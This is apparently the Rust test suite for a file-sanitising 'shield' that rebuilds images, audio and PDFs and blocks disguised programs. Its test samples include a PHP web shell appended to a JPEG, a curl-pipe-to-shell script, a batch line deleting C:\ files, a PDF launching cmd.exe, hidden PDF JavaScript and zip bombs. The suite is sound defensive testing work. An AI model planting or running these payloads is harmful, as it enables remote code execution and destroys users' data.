//! Shield against real attack techniques. Every malicious sample is built here
//! from scratch; none of them contain working malware.

use std::io::Write;

use flate2::write::ZlibEncoder;
use flate2::Compression;
use image::{ImageBuffer, ImageFormat, Rgb, Rgba};
use treeline_shield::names::NameProblem;
use treeline_shield::rules::EICAR;
use treeline_shield::sniff::SafeKind;
use treeline_shield::{BlockReason, Shield, Verdict};

const JPEG: &[u8] = include_bytes!("fixtures/plain.jpg");
const OPUS: &[u8] = include_bytes!("fixtures/voice.opus");

fn shield() -> Shield {
    Shield::new()
}

fn blocked(v: Verdict) -> BlockReason {
    match v {
        Verdict::Blocked(r) => r,
        Verdict::Clean(f) => panic!("expected a block, got clean {}", f.name),
    }
}

fn clean(v: Verdict) -> treeline_shield::CleanFile {
    match v {
        Verdict::Clean(f) => f,
        Verdict::Blocked(r) => panic!("expected clean, got {r:?}: {}", r.message()),
    }
}

fn contains(hay: &[u8], needle: &[u8]) -> bool {
    hay.windows(needle.len()).any(|w| w == needle)
}

fn encode(img: image::DynamicImage, fmt: ImageFormat) -> Vec<u8> {
    let mut out = std::io::Cursor::new(Vec::new());
    img.write_to(&mut out, fmt).unwrap();
    out.into_inner()
}

fn zip_tail() -> Vec<u8> {
    // A minimal ZIP: local header, central directory, end-of-central-directory.
    let mut z = b"PK\x03\x04\x14\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\x07\0\0\0run.bat".to_vec();
    z.extend_from_slice(b"PK\x01\x02\x14\0\x14\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\x07\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0\0run.bat");
    z.extend_from_slice(b"PK\x05\x06\0\0\0\0\x01\0\x01\0\x35\0\0\0\x25\0\0\0\0\0");
    z
}

// ---------- Photos ----------

#[test]
fn real_photo_is_rebuilt_and_verifiable_by_receiver() {
    let s = shield();
    let f = clean(s.check_outgoing("Lake at dawn.jpg", JPEG));
    assert_eq!(f.kind, SafeKind::Jpeg);
    assert_eq!(f.name, "Lake at dawn.jpg");
    assert_ne!(f.bytes, JPEG, "the photo is re-drawn, not passed through");
    assert!(f.media.matches(&f.bytes));
    // The receiver checks it again.
    assert!(s.check_incoming(&f.media, &f.bytes).is_clean());
}

#[test]
fn gps_location_and_camera_data_are_stripped() {
    // Insert an EXIF block with GPS and a camera serial right after the JPEG start marker.
    let mut exif = b"Exif\0\0MM\0*\0\0\0\x08GPSLatitude 49.2827N GPSLongitude 123.1207W CameraSerial SN-88213".to_vec();
    let len = (exif.len() + 2) as u16;
    let mut with_exif = vec![0xff, 0xd8, 0xff, 0xe1];
    with_exif.extend_from_slice(&len.to_be_bytes());
    with_exif.append(&mut exif);
    with_exif.extend_from_slice(&JPEG[2..]);
    assert!(contains(&with_exif, b"GPSLatitude"));

    let f = clean(shield().check_outgoing("photo.jpg", &with_exif));
    assert!(!contains(&f.bytes, b"Exif"));
    assert!(!contains(&f.bytes, b"GPSLatitude"));
    assert!(!contains(&f.bytes, b"SN-88213"));
    assert!(f.changes.iter().any(|c| c.contains("location")));
}

#[test]
fn photo_with_hidden_zip_is_blocked() {
    let mut polyglot = JPEG.to_vec();
    polyglot.extend(zip_tail());
    let r = blocked(shield().check_outgoing("cat.jpg", &polyglot));
    assert!(matches!(r, BlockReason::Signature { ref rule_id, .. } if rule_id == "zip-appended"), "{r:?}");
}

#[test]
fn photo_with_php_web_shell_is_blocked() {
    let mut shell = JPEG.to_vec();
    shell.extend_from_slice(b"<?php system($_GET['c']); ?>");
    let r = blocked(shield().check_outgoing("avatar.jpg", &shell));
    assert!(matches!(r, BlockReason::Signature { ref rule_id, .. } if rule_id == "php-tag"));
}

#[test]
fn photo_with_hidden_windows_program_is_blocked() {
    let mut evil = JPEG.to_vec();
    evil.extend_from_slice(b"MZ\x90\0\x03\0\0\0\x04\0\0\0This program cannot be run in DOS mode.\r\r\n$");
    let r = blocked(shield().check_outgoing("sunset.jpg", &evil));
    assert!(matches!(r, BlockReason::Signature { ref rule_id, .. } if rule_id == "pe-dos-stub"));
}

#[test]
fn image_decompression_bomb_is_blocked() {
    // A tiny PNG whose header claims to be 60,000 × 60,000 pixels.
    let mut png = encode(image::DynamicImage::ImageRgb8(ImageBuffer::from_pixel(1, 1, Rgb([0u8, 0, 0]))), ImageFormat::Png);
    png[16..20].copy_from_slice(&60_000u32.to_be_bytes());
    png[20..24].copy_from_slice(&60_000u32.to_be_bytes());
    let mut crc = flate2::Crc::new();
    crc.update(&png[12..29]);
    png[29..33].copy_from_slice(&crc.sum().to_be_bytes());
    let r = blocked(shield().check_outgoing("bomb.png", &png));
    assert!(matches!(r, BlockReason::ImageTooLarge { .. } | BlockReason::BrokenImage(_)), "{r:?}");
}

#[test]
fn transparent_png_and_gif_are_rebuilt() {
    let png = encode(image::DynamicImage::ImageRgba8(ImageBuffer::from_pixel(40, 30, Rgba([10, 200, 80, 128]))), ImageFormat::Png);
    let f = clean(shield().check_outgoing("sticker.png", &png));
    assert_eq!(f.kind, SafeKind::Png, "transparency is kept as PNG");

    let gif = encode(image::DynamicImage::ImageRgb8(ImageBuffer::from_pixel(20, 20, Rgb([200u8, 100, 0]))), ImageFormat::Gif);
    let f = clean(shield().check_outgoing("wave.gif", &gif));
    assert!(matches!(f.kind, SafeKind::Jpeg | SafeKind::Png));
}

#[test]
fn huge_photo_is_scaled_for_the_mesh() {
    let big = encode(image::DynamicImage::ImageRgb8(ImageBuffer::from_pixel(4000, 3000, Rgb([90u8, 120, 160]))), ImageFormat::Jpeg);
    let f = clean(shield().check_outgoing("big.jpg", &big));
    let out = image::load_from_memory(&f.bytes).unwrap();
    assert_eq!((out.width(), out.height()), (2560, 1920));
}

// ---------- Disguised programs and name tricks ----------

#[test]
fn windows_program_renamed_as_photo_is_blocked() {
    let exe = b"MZ\x90\0\x03\0\0\0\x04\0\0\0\xff\xff\0\0This program cannot be run in DOS mode.";
    assert!(matches!(blocked(shield().check_outgoing("beach.jpg", exe)), BlockReason::DangerousType(_)));
}

#[test]
fn android_app_and_office_docs_are_blocked() {
    let apk = b"PK\x03\x04\x14\0\x08\0\x08\0AndroidManifest.xml....";
    let r = blocked(shield().check_outgoing("game.pdf", apk));
    assert!(matches!(r, BlockReason::DangerousType(w) if w.contains("ZIP")));
    let ole = b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1\0\0\0\0\0\0\0\0";
    assert!(matches!(blocked(shield().check_outgoing("invoice.doc", ole)), BlockReason::DangerousType(_)));
}

#[test]
fn right_to_left_override_name_is_blocked() {
    // Displays as "photoexe.jpg".
    let r = blocked(shield().check_outgoing("photo\u{202e}gpj.exe", JPEG));
    assert_eq!(r, BlockReason::Name(NameProblem::HiddenCharacters));
}

#[test]
fn double_and_mismatched_extensions_are_blocked() {
    assert!(matches!(blocked(shield().check_outgoing("lake.jpg.exe", JPEG)), BlockReason::Name(NameProblem::BlockedExtension(_))));
    assert!(matches!(blocked(shield().check_outgoing("lake.pdf", JPEG)), BlockReason::Name(NameProblem::Mismatch { .. })));
}

#[test]
fn scripts_pretending_to_be_text_are_blocked() {
    let sh = b"#!/bin/sh\ncurl http://example.invalid/x | sh\n";
    assert!(matches!(blocked(shield().check_outgoing("notes.txt", sh)), BlockReason::DangerousType(_)));
    let html = b"  <HTML><script>steal()</script>";
    assert!(matches!(blocked(shield().check_outgoing("readme.txt", html)), BlockReason::DangerousType(_)));
    let bat = b"@echo off\r\ndel /q C:\\*";
    assert!(matches!(blocked(shield().check_outgoing("list.txt", bat)), BlockReason::DangerousType(_)));
}

#[test]
fn eicar_test_file_is_blocked() {
    assert!(matches!(blocked(shield().check_outgoing("test.txt", EICAR)), BlockReason::Signature { .. }));
}

#[test]
fn plain_text_passes_and_loses_direction_tricks() {
    let f = clean(shield().check_outgoing("trail notes.txt", "Washout past the 2nd bridge. Use the \u{202e}left fork.".as_bytes()));
    assert!(!String::from_utf8(f.bytes).unwrap().contains('\u{202e}'));
    assert!(f.changes.iter().any(|c| c.contains("direction")));
}

#[test]
fn unknown_and_oversized_files_are_blocked() {
    assert_eq!(blocked(shield().check_outgoing("x.bin", &[0u8, 159, 146, 150, 255, 0, 1])), BlockReason::UnknownType);
    let big = vec![b'a'; 26 * 1024 * 1024];
    assert!(matches!(blocked(shield().check_outgoing("big.txt", &big)), BlockReason::TooLarge { .. }));
    assert_eq!(blocked(shield().check_outgoing("empty.txt", b"")), BlockReason::Empty);
}

// ---------- Voice clips ----------

#[test]
fn real_voice_clip_is_repackaged_without_tags() {
    assert!(contains(OPUS, b"secret title"));
    let f = clean(shield().check_outgoing("choir.opus", OPUS));
    assert_eq!(f.kind, SafeKind::OggOpus);
    assert!(!contains(&f.bytes, b"secret title"));
    assert!(!contains(&f.bytes, b"GPS"));
    let ms = f.media.duration_ms.unwrap();
    assert!((2_900..=3_100).contains(&ms), "about 3 s, got {ms} ms");
    // The rebuilt clip is itself valid and stable.
    let again = clean(shield().check_outgoing("choir.opus", &f.bytes));
    assert_eq!(again.bytes, f.bytes);
}

#[test]
fn voice_clip_with_appended_payload_is_blocked() {
    let mut evil = OPUS.to_vec();
    evil.extend_from_slice(b"MZ\x90\0hidden program here");
    assert!(matches!(blocked(shield().check_outgoing("hi.opus", &evil)), BlockReason::BrokenAudio(_)));
}

#[test]
fn voice_clip_with_second_stream_or_corruption_is_blocked() {
    let mut chained = OPUS.to_vec();
    chained.extend_from_slice(OPUS);
    assert!(matches!(blocked(shield().check_outgoing("hi.opus", &chained)), BlockReason::BrokenAudio(_)));

    let mut corrupt = OPUS.to_vec();
    let mid = corrupt.len() / 2;
    corrupt[mid] ^= 0x55;
    assert!(matches!(blocked(shield().check_outgoing("hi.opus", &corrupt)), BlockReason::BrokenAudio(_)));
}

// ---------- PDFs ----------

fn pdf(body: &str) -> Vec<u8> {
    format!("%PDF-1.7\n{body}\ntrailer << /Root 1 0 R >>\n%%EOF\n").into_bytes()
}

fn flate(data: &[u8]) -> Vec<u8> {
    let mut e = ZlibEncoder::new(Vec::new(), Compression::default());
    e.write_all(data).unwrap();
    e.finish().unwrap()
}

fn pdf_with_stream(dict: &str, data: &[u8]) -> Vec<u8> {
    let mut v = format!("%PDF-1.7\n1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n5 0 obj << {dict} /Length {} >>\nstream\n", data.len()).into_bytes();
    v.extend_from_slice(data);
    v.extend_from_slice(b"\nendstream\nendobj\ntrailer << /Root 1 0 R >>\n%%EOF\n");
    v
}

#[test]
fn plain_pdf_passes_and_links_are_counted() {
    let doc = pdf("1 0 obj << /Type /Catalog /Pages 2 0 R >> endobj\n3 0 obj << /Type /Annot /A << /S /URI /URI (https://example.org) >> >> endobj");
    let f = clean(shield().check_outgoing("trail map.pdf", &doc));
    assert!(f.changes.iter().any(|c| c.contains("1 web link")));
}

#[test]
fn pdf_with_javascript_is_blocked() {
    let doc = pdf("1 0 obj << /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert('hi')) >> >> endobj");
    assert!(matches!(blocked(shield().check_outgoing("form.pdf", &doc)), BlockReason::PdfActive(_)));
}

#[test]
fn pdf_with_disguised_javascript_name_is_blocked() {
    let doc = pdf("1 0 obj << /Type /Catalog /OpenAction << /S /J#61vaScript /J#53 (x) >> >> endobj");
    assert!(matches!(blocked(shield().check_outgoing("form.pdf", &doc)), BlockReason::PdfActive(_)));
}

#[test]
fn pdf_with_javascript_hidden_in_compressed_object_stream_is_blocked() {
    // Padded with ordinary objects so it really compresses (tiny inputs get
    // stored uncompressed, which would make this test too easy).
    let mut objs = String::new();
    for i in 0..60 {
        objs.push_str(&format!("{} 0 << /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] >>\n", 10 + i));
    }
    objs.push_str("7 0 << /S /JavaScript /JS (this.exportDataObject()) >>");
    let hidden = flate(objs.as_bytes());
    let doc = pdf_with_stream("/Type /ObjStm /N 1 /First 4 /Filter /FlateDecode", &hidden);
    assert!(!contains(&doc, b"JavaScript"), "invisible without decompressing");
    assert!(matches!(blocked(shield().check_outgoing("report.pdf", &doc)), BlockReason::PdfActive(_)));
}

#[test]
fn pdf_object_stream_in_unreadable_encoding_is_blocked() {
    let doc = pdf_with_stream("/Type /ObjStm /N 1 /First 4 /Filter /LZWDecode", b"\x80\x0b\x60\x50\x22\x0c\x0c\x85\x01");
    assert!(matches!(blocked(shield().check_outgoing("report.pdf", &doc)), BlockReason::PdfUninspectable(_)));
}

#[test]
fn pdf_launch_embedded_file_and_encryption_are_blocked() {
    let launch = pdf("1 0 obj << /OpenAction << /S /Launch /F (cmd.exe) >> >> endobj");
    assert!(matches!(blocked(shield().check_outgoing("a.pdf", &launch)), BlockReason::PdfActive(_)));
    let embedded = pdf("1 0 obj << /Names << /EmbeddedFiles 4 0 R >> >> endobj");
    assert!(matches!(blocked(shield().check_outgoing("a.pdf", &embedded)), BlockReason::PdfActive(_)));
    let enc = pdf("1 0 obj << /Type /Catalog >> endobj\ntrailer << /Encrypt 9 0 R >>");
    assert_eq!(blocked(shield().check_outgoing("a.pdf", &enc)), BlockReason::PdfEncrypted);
}

#[test]
fn pdf_zip_bomb_is_blocked() {
    let bomb = flate(&vec![0u8; 70 * 1024 * 1024]);
    assert!(bomb.len() < 200_000, "the bomb is tiny on disk: {} bytes", bomb.len());
    let doc = pdf_with_stream("/Filter /FlateDecode", &bomb);
    assert_eq!(blocked(shield().check_outgoing("bomb.pdf", &doc)), BlockReason::PdfBomb);
}

// ---------- In transit ----------

#[test]
fn file_changed_after_signing_is_blocked_by_receiver() {
    let s = shield();
    let f = clean(s.check_outgoing("lake.jpg", JPEG));
    let mut tampered = f.bytes.clone();
    let n = tampered.len();
    tampered[n / 2] ^= 1;
    assert_eq!(blocked(s.check_incoming(&f.media, &tampered)), BlockReason::TamperedInTransit);
}

#[test]
fn messages_are_human_readable() {
    let r = blocked(shield().check_outgoing("beach.jpg", b"MZ\x90\0"));
    assert_eq!(r.message(), "This is a Windows program (EXE/DLL). Treeline doesn't send programs, scripts, archives or documents that can run code.");
}
